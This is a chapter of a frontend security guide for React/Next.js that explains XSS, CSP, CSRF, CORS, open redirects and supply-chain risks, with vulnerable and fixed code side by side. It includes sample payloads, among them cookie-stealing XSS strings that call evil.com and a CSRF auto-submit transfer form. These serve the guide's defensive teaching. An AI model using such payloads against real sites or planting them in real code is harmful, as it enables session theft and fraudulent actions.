# Part E: Frontend Security

# Chapter 23: Frontend Security In Depth

## 23.1 The mindset

1. **The client is hostile territory.** Everything in the browser (JS code, network calls, localStorage, hidden form fields, disabled buttons, route guards) can be read and modified by the user. Security decisions happen on the **server**.
2. **The frontend's job in security** is to (a) not introduce vulnerabilities (mainly XSS), (b) protect the user's session and data in their browser, (c) not leak secrets or data, and (d) deploy defence-in-depth headers (CSP etc.).
3. A single XSS defeats most other defences (CSRF tokens can be read, actions performed as the user, data exfiltrated). So **XSS prevention is priority #1**.

```
 Threat model for a React/Next.js app
   Attacker -> injects script (XSS)           -> steals data, acts as user, keylogs
   Attacker -> tricks user's browser (CSRF)   -> unwanted state-changing request
   Attacker -> frames your site (clickjacking)-> tricks clicks
   Attacker -> abuses redirects              -> phishing via your domain
   Attacker -> reads your bundle              -> finds secrets, hidden endpoints, admin routes
   Attacker -> compromises a dependency       -> malicious code in your bundle (supply chain)
   Attacker -> calls your APIs directly       -> bypasses all client-side checks
```

## 23.2 XSS (Cross-Site Scripting)

XSS = attacker-controlled data gets **executed as code** in your page's origin. Three types:

| Type | Where the payload lives | Example |
|---|---|---|
| **Stored** | In your DB (comment, profile bio, product review) | Bio = `<img src=x onerror=fetch('//evil.com?c='+document.cookie)>` shown to every visitor |
| **Reflected** | In the request (URL param), echoed back by the server | `/search?q=<script>...</script>` rendered into HTML |
| **DOM-based** | Client JS reads a source (`location.hash`, `postMessage`) and writes to a sink (`innerHTML`) without escaping | `el.innerHTML = location.hash.slice(1)` |

### What React protects you from

React **escapes** text by default. `{userInput}` in JSX becomes a text node, never HTML:

```jsx
const bio = '<img src=x onerror=alert(1)>';
<p>{bio}</p>    // renders the literal text "<img src=x onerror=alert(1)>", safe
```

### Where React does NOT protect you (the sinks to audit)

**1. `dangerouslySetInnerHTML`**

```jsx
// VULNERABLE: renders attacker HTML (stored XSS if `comment.html` comes from users)
<div dangerouslySetInnerHTML={{ __html: comment.html }} />

// FIX: sanitize with DOMPurify (allowlist-based HTML sanitizer), ideally ALSO on the server
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(comment.html, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'ul', 'ol', 'li', 'br', 'code', 'pre'],
  ALLOWED_ATTR: ['href', 'title'],
});
<div dangerouslySetInnerHTML={{ __html: clean }} />

// Even better: don't accept HTML. Accept Markdown and render it with a library that
// does NOT allow raw HTML (react-markdown without rehype-raw), or store plain text.
```

**2. `javascript:` URLs in `href`/`src`/`action`**

```jsx
// VULNERABLE: user's "website" field = "javascript:fetch('//evil.com',{method:'POST',body:document.cookie})"
<a href={user.website}>My website</a>
// React 16.9+ WARNS about javascript: URLs and React 19 blocks them in href (replacing them
// with a safe value), but don't rely on that, and it doesn't cover all sinks (e.g. window.open, location).

// FIX: validate the protocol with an allowlist
function safeUrl(input) {
  try {
    const url = new URL(input, window.location.origin);   // resolves relative URLs too
    return ['http:', 'https:', 'mailto:'].includes(url.protocol) ? url.href : '#';
  } catch {
    return '#';   // unparseable
  }
}
<a href={safeUrl(user.website)} target="_blank" rel="noopener noreferrer">My website</a>
// rel="noopener" stops the opened page from controlling yours via window.opener (reverse tabnabbing).
// Modern browsers imply noopener for target=_blank, but keep it explicit for older ones.
```

**3. Direct DOM sinks in refs/effects**: `ref.current.innerHTML = x`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval(x)`, `new Function(x)`, `setTimeout('string')`, `location = userInput`, `window.open(userInput)`, jQuery `$(userInput)`.

**4. Spreading untrusted props**

```jsx
// VULNERABLE: if attrs comes from an API/CMS, it can contain dangerouslySetInnerHTML,
// href: 'javascript:...', or event-ish things for custom elements.
<div {...attrsFromCms} />
// FIX: pick known-safe fields explicitly.
<div className={cms.className} title={cms.title} />
```

**5. Server-side injection into `<script>` tags (SSR/JSON-LD/initial state)**

```jsx
// VULNERABLE: if product.name contains "</script><script>alert(1)</script>", it breaks out
// of the script tag, because the HTML parser sees </script> before JSON.parse ever runs.
<script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(jsonLd) }} />

// FIX: escape '<' (and U+2028/2029) in the serialized JSON
const safeJson = JSON.stringify(jsonLd).replace(/</g, '\\u003c');
<script type="application/ld+json" dangerouslySetInnerHTML={{ __html: safeJson }} />
// (Libraries like serialize-javascript do this for initial-state injection.)
```

**6. Third-party libraries that render HTML**: markdown renderers with HTML enabled, rich-text editors, charting tooltips with HTML formatters, map popups. Read their docs for "sanitize" options.

**7. Template injection in other frameworks/server templates** (`v-html`, Angular `bypassSecurityTrust*`, server-side EJS `<%-`): same idea, different names.

### Trusted Types (defence in depth for DOM XSS)

A browser feature (Chromium) enforced via CSP: `require-trusted-types-for 'script'` makes dangerous sinks like `innerHTML` **throw** unless given a `TrustedHTML` object created by an approved policy (e.g. one that runs DOMPurify). It turns "remember to sanitize" into "can't forget".

## 23.3 Content Security Policy (CSP)

CSP is an HTTP header telling the browser **which scripts/styles/connections are allowed**. If XSS happens anyway, a strict CSP stops the injected script from running or from sending data out.

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m' 'strict-dynamic';   # only scripts with this request's nonce (and what they load)
  style-src 'self' 'nonce-r4nd0m';
  img-src 'self' data: https://cdn.example.in;
  connect-src 'self' https://api.example.in;            # where fetch/XHR/WebSocket may go (limits exfiltration)
  frame-ancestors 'none';                               # nobody may iframe us (clickjacking)
  base-uri 'none';                                      # stop <base> tag hijacking relative URLs
  form-action 'self';
  object-src 'none';
  upgrade-insecure-requests;
```

- Avoid `'unsafe-inline'` and `'unsafe-eval'` in `script-src`: they largely defeat the point.
- **Nonce-based CSP**: the server generates a random nonce per request and adds it to the header and to every legit `<script nonce="...">`. Injected scripts don't know the nonce.
- Roll out with **`Content-Security-Policy-Report-Only`** + a `report-to` endpoint first, fix violations, then enforce.

### CSP with nonces in Next.js

```ts
// proxy.ts (middleware.ts before Next 16)
import { NextResponse, type NextRequest } from 'next/server';

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');   // new random nonce per request
  const isDev = process.env.NODE_ENV !== 'production';
  const csp = [
    `default-src 'self'`,
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'${isDev ? " 'unsafe-eval'" : ''}`,  // dev needs eval for HMR
    `style-src 'self' 'nonce-${nonce}'`,
    `img-src 'self' blob: data:`,
    `connect-src 'self'`,
    `object-src 'none'`, `base-uri 'self'`, `form-action 'self'`, `frame-ancestors 'none'`,
    `upgrade-insecure-requests`,
  ].join('; ');

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set('x-nonce', nonce);          // Next reads this and applies the nonce to its own scripts
  requestHeaders.set('Content-Security-Policy', csp);
  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set('Content-Security-Policy', csp);
  return response;
}
// Read the nonce in a Server Component with (await headers()).get('x-nonce') to pass to <Script nonce>.
// Trade-off: nonces require DYNAMIC rendering (a new nonce per request), so pages can't be fully static.
```

## 23.4 Other security headers

| Header | Value | Protects against |
|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | SSL stripping / downgrade to HTTP |
| `X-Content-Type-Options` | `nosniff` | Browser treating a JSON/upload as executable script |
| `X-Frame-Options` / CSP `frame-ancestors` | `DENY` / `'none'` | Clickjacking |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Leaking full URLs (with tokens/IDs) to other sites |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Third-party/injected code using powerful APIs |
| `Cross-Origin-Opener-Policy` | `same-origin` | Cross-window attacks (and enables cross-origin isolation) |

In Next.js, set static headers in `next.config` `headers()`; dynamic ones (nonce CSP) in the proxy.

## 23.5 Token storage and session security

Covered in Chapter 21.1. Summary for interviews:

- `localStorage`/`sessionStorage`: readable by any script on the origin → stolen by XSS, including XSS in a compromised npm package or third-party script. Avoid for long-lived or high-value tokens.
- **httpOnly + Secure + SameSite cookies**: not readable by JS. Pair with CSRF defences.
- Short-lived access tokens in memory + refresh token in an httpOnly cookie is a reasonable SPA pattern; a **BFF** is better for OAuth tokens (tokens never reach the browser).
- On logout: invalidate server-side, clear cookies, clear client caches (React Query, Redux persisted state, service worker caches containing user data).

## 23.6 CSRF (Cross-Site Request Forgery)

The attacker's site makes the victim's browser send a request to your site; the browser attaches your cookies automatically.

```html
<!-- on evil.com: the victim is logged in to bank.in -->
<form action="https://bank.in/api/transfer" method="POST" id="f">
  <input name="to" value="attacker" /><input name="amount" value="50000" />
</form>
<script>document.getElementById('f').submit()</script>
```

Defences (layered):

1. **`SameSite=Lax` (or `Strict`) cookies**: not sent on cross-site POSTs. Lax is the browser default for cookies without the attribute in Chromium, but set it explicitly.
2. **Never change state on GET** (Lax still sends cookies on top-level GET navigations).
3. **Check `Origin`/`Sec-Fetch-Site` headers** on state-changing requests (Next.js Server Actions do an Origin vs Host check automatically).
4. **CSRF tokens** (synchronizer token or double-submit cookie) for older browsers / when you need `SameSite=None` (cross-site embeds).
5. JSON APIs requiring `Content-Type: application/json` force a CORS preflight for cross-origin requests, which blocks simple-form CSRF, but don't rely on that alone (and only if CORS is strict).

**Note:** CORS is **not** a CSRF defence. CORS controls whether a cross-origin script can *read* the response; a form POST still *sends* and the server still *acts*.

## 23.7 CORS (what the frontend dev must understand)

```
 Browser on https://app.shop.in calls https://api.shop.in/orders with credentials
   1. (non-simple request) PREFLIGHT: OPTIONS /orders
        Origin: https://app.shop.in
        Access-Control-Request-Method: POST
        Access-Control-Request-Headers: content-type, authorization
   2. Server answers:
        Access-Control-Allow-Origin: https://app.shop.in      (exact origin, NOT * with credentials)
        Access-Control-Allow-Credentials: true
        Access-Control-Allow-Methods: GET, POST
        Access-Control-Allow-Headers: content-type, authorization
   3. Browser sends the real request and lets JS read the response.
```

- "CORS error" is the **browser** protecting users; the request often reached the server. Postman doesn't care about CORS because it isn't a browser.
- Dangerous server misconfig: reflecting any `Origin` with `Allow-Credentials: true` lets any website read your users' data.
- Frontend fix for dev: a dev-server proxy (Vite `server.proxy`, Next rewrites), not `mode: 'no-cors'` (that gives you an opaque, unreadable response).

## 23.8 Clickjacking

The attacker loads your site in an invisible iframe and overlays a fake button ("Claim ₹500 cashback") exactly over your real "Confirm payment" button. Defence: `frame-ancestors 'none'` (or a specific allowlist) and `X-Frame-Options: DENY`.

## 23.9 Open redirects

```js
// VULNERABLE: /login?next=https://evil-shop.in/login
router.push(searchParams.get('next'));       // after login, user lands on a phishing clone
// Also dangerous: next=//evil.com (protocol-relative), next=/\evil.com (browser normalizes \ to /),
// next=javascript:... (if passed to location.href)

// FIX: allow only same-origin relative paths
function safeNext(next) {
  if (typeof next !== 'string' || !next.startsWith('/') || next.startsWith('//') || next.startsWith('/\\')) return '/';
  const url = new URL(next, window.location.origin);
  return url.origin === window.location.origin ? url.pathname + url.search + url.hash : '/';
}
```

Open redirects also break OAuth: a lax `redirect_uri` check can leak authorization codes (backend guide Ch 34).

## 23.10 `postMessage` security

Used for iframes, popups (OAuth/payment gateway windows), and micro-frontends.

```js
// RECEIVER: VULNERABLE: accepts messages from ANY origin and trusts the data
window.addEventListener('message', (e) => {
  document.getElementById('out').innerHTML = e.data.html;   // DOM XSS from any site that can open/frame us
});

// FIX: check origin with an exact match, validate the shape, never use HTML sinks
const TRUSTED = new Set(['https://checkout.payments.in']);
window.addEventListener('message', (e) => {
  if (!TRUSTED.has(e.origin)) return;                       // exact match (not .includes / endsWith tricks)
  if (typeof e.data !== 'object' || e.data?.type !== 'payment-result') return;
  setStatus(e.data.status === 'success' ? 'success' : 'failed');   // then CONFIRM with your server!
});

// SENDER: always specify the target origin, never '*' for sensitive data
popup.postMessage({ type: 'init', orderId }, 'https://checkout.payments.in');
```

Never trust a client-side "payment success" message; verify the payment with your backend (signature verification / server-to-server status check).

## 23.11 Secrets and data leaking into the bundle

- **Everything in the client bundle is public.** Minification is not encryption.
- In Next.js, only env vars prefixed `NEXT_PUBLIC_` are inlined into client code. In Vite, `VITE_`. Prefixing a secret with them = publishing it. A frequent real-world leak: `NEXT_PUBLIC_OPENAI_KEY`, `VITE_STRIPE_SECRET`, Firebase admin keys, or the Google Maps key without referrer restrictions.
- Public keys (Firebase web config, Stripe *publishable* key, Maps keys) are *meant* to be public, but must be **restricted** (referrer/domain restrictions, security rules, quotas).
- **Source maps** in production expose your original source. Upload them privately to your error tracker instead of serving them publicly, or accept the trade-off consciously.
- **RSC payload leaks**: props passed to Client Components are serialized into the page. Passing a full `user` DB object leaks `passwordHash`, `email`, internal flags. Use DTOs (Chapter 21.3). React has experimental **taint APIs** (`experimental_taintObjectReference`, `experimental_taintUniqueValue`) to make the build/runtime throw if a specific object or secret is passed to the client.
- `console.log` of tokens/PII in production, and analytics/session-replay tools capturing form fields (mask inputs!).
- URLs: don't put tokens or PII in query strings (they end up in logs, browser history, and `Referer` headers).

## 23.12 Server Actions & RSC: framework-level security

- Server Actions are **public POST endpoints** (Chapter 20.4): authenticate, authorize, validate, rate-limit inside each.
- Don't return more data than needed from actions; the return value goes to the client.
- `'use server'` files export **every** exported async function as an action. Don't export internal helpers from a `'use server'` file (keep them in a `server-only` module).
- **Keep the framework patched.** In December 2025, a critical vulnerability in React Server Components (**CVE-2025-55182**, nicknamed "React2Shell", CVSS 10.0) allowed **unauthenticated remote code execution** through unsafe deserialization of the RSC "Flight" request payload. It affected the `react-server-dom-*` packages used by frameworks like Next.js, and was fixed in patched React 19.x releases and the matching Next.js releases. Apps with no custom Server Actions could still be vulnerable just by supporting RSC. Lesson: subscribe to security advisories for your framework, run `npm audit`/Dependabot, and be able to ship a patch release within hours.

## 23.13 Third-party scripts and supply chain

- Every `<script src="https://third-party...">` (analytics, chat, A/B testing, ads) runs with **full access** to your page: it can read the DOM, form inputs, and non-httpOnly storage. A compromised vendor = compromised site. (Real example class: Magecart attacks skimming card details from checkout pages via injected scripts.)
- Minimize them, especially on login and checkout pages; use CSP to allowlist; prefer server-side integrations (server-side tagging).
- **Subresource Integrity (SRI)** for scripts from CDNs with fixed versions:

```html
<script src="https://cdn.example.com/lib@3.2.1/lib.min.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
        crossorigin="anonymous"></script>
<!-- if the file's hash doesn't match (CDN compromised), the browser refuses to run it -->
```

- npm supply chain: commit **lockfiles**, use `npm ci` in CI, review new dependencies (popularity, maintainers, install scripts), consider `--ignore-scripts`, pin versions, enable Dependabot/Renovate, and watch for typosquats (`reacct-dom`). Real incidents: event-stream (2018), ua-parser-js (2021), the `node-ipc` protestware (2022), and the 2025 npm attacks where maintainers of very popular packages (chalk/debug) were phished and the "Shai-Hulud" worm spread through compromised packages.

## 23.14 Other client-side issues

- **Prototype pollution** in client code: merging untrusted JSON with a naive deep merge (`merge(config, JSON.parse(hash))`) lets `__proto__` keys pollute `Object.prototype`, which can lead to DOM XSS via "gadgets" in libraries. Use safe merges, `Object.create(null)`, or schema validation.
- **ReDoS**: catastrophic-backtracking regexes on user input freeze the main thread (e.g. `/(a+)+$/`). Keep validation regexes simple.
- **Sensitive data in storage**: IndexedDB/localStorage/service-worker caches persist on shared devices. Clear them on logout; don't store PII unnecessarily.
- **Autofill and `autocomplete`**: use correct values; `autocomplete="off"` on OTP/credit-card fields is often ignored by browsers, so design accordingly.
- **Client-side rate limiting/validation/price calculation is UX only.** The server must recompute.

## 23.15 Security checklist for a React/Next.js app

```
 [ ] No dangerouslySetInnerHTML with unsanitized data (DOMPurify / no HTML at all)
 [ ] URL protocol allowlist for user-provided links; rel="noopener noreferrer"
 [ ] Strict CSP (nonce-based), frame-ancestors, HSTS, nosniff, Referrer-Policy, Permissions-Policy
 [ ] Auth in httpOnly Secure SameSite cookies; no tokens in localStorage/URLs
 [ ] CSRF: SameSite + Origin checks (+ tokens if needed); no state change on GET
 [ ] Every Server Action / Route Handler: authN, authZ, Zod validation, rate limit
 [ ] Data Access Layer with DTOs; 'server-only' on server modules; no secrets in NEXT_PUBLIC_/VITE_
 [ ] Safe redirects (relative same-origin only); postMessage origin checks
 [ ] Third-party scripts minimized, CSP-allowlisted, SRI where possible; none on checkout if avoidable
 [ ] Dependencies: lockfile, npm ci, audit, Dependabot, patched framework (React/Next advisories)
 [ ] Logout clears server session + all client caches
 [ ] No sensitive data in logs, analytics, session replays (mask inputs) or public source maps
```

## 23.16 Interview follow-ups

**Q: Is React immune to XSS?**
No. It escapes text interpolation, but XSS still happens via `dangerouslySetInnerHTML`, `javascript:` URLs, direct DOM manipulation in refs/effects, spreading untrusted props, unsafe server-side script injection (JSON in `<script>`), and vulnerable third-party libraries.

**Q: How does CSP mitigate XSS?**
It tells the browser which script sources are allowed. With a nonce-based policy and no `unsafe-inline`, injected inline scripts and event handlers don't execute; `connect-src` limits where stolen data can be sent. It's defence in depth: it doesn't fix the injection, it limits the damage.

**Q: localStorage vs httpOnly cookie for JWTs?**
localStorage is readable by any JS on the origin, so XSS (including through a compromised dependency) can exfiltrate the token and use it from anywhere until it expires. httpOnly cookies can't be read by JS; they need CSRF protection (SameSite, Origin checks), which is a smaller, well-understood problem. Prefer httpOnly cookies; if you must use bearer tokens, keep them short-lived and in memory.

**Q: CORS vs CSRF?**
CORS is a browser mechanism that relaxes the same-origin policy for *reading* cross-origin responses. CSRF is an attack where a cross-site request *causes an action* using the victim's cookies. CORS doesn't stop the request from being sent; SameSite cookies, Origin checks and CSRF tokens do.

**Q: Your Next.js app uses middleware for auth. What's the risk?**
Middleware/proxy checks can be bypassed or misconfigured (matcher gaps; CVE-2025-29927 bypassed middleware via an internal header). Use middleware only for optimistic redirects, and enforce authorization in the data layer, Server Actions and Route Handlers.

**Q: A payment popup posts "success" back to your page. Do you mark the order paid?**
No. Verify `event.origin`, but treat the message only as a hint to check status. Confirm with your backend, which verifies with the payment gateway (signature/webhook/server-to-server API). The client can be spoofed.

\newpage
